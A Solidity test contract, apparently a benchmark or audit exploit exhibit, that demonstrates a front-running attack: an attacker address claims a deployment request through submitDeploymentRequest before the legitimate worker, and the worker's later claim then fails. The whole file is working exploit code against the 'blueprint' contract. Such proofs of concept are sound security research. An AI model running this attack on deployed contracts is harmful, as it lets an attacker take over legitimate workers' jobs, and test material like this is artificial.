// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_213_L04_r1 is ExhibitHarness {
    uint256 internal constant SIGNER_PK = 0xA11CE;
    address internal constant ATTACKER = address(0xB0B);
    address internal constant WORKER = address(0xCAFE);

    function _createRequest(bytes32 pid, string memory proposal, string memory url)
        internal
        returns (bytes32 requestID)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        requestID = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _attacker(ATTACKER);

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";

        bytes32 req1 = _createRequest(pid1, proposal, url);
        bytes32 req2 = _createRequest(pid2, proposal, url);

        bytes memory claim1 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid1, req1
        );
        vm.prank(WORKER);
        bool okBefore = _probe("workerClaim", address(blueprint), claim1);
        assertTrue(okBefore, "legitimate worker claim before attack failed");

        vm.prank(ATTACKER);
        bool accepted = blueprint.submitDeploymentRequest(pid2, req2);
        assertTrue(accepted, "attacker claim failed");

        bytes memory claim2 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid2, req2
        );
        vm.prank(WORKER);
        bool okAfter = _probe("workerClaim", address(blueprint), claim2);
        assertFalse(okAfter, "legitimate worker claim after attack should fail");
    }
}
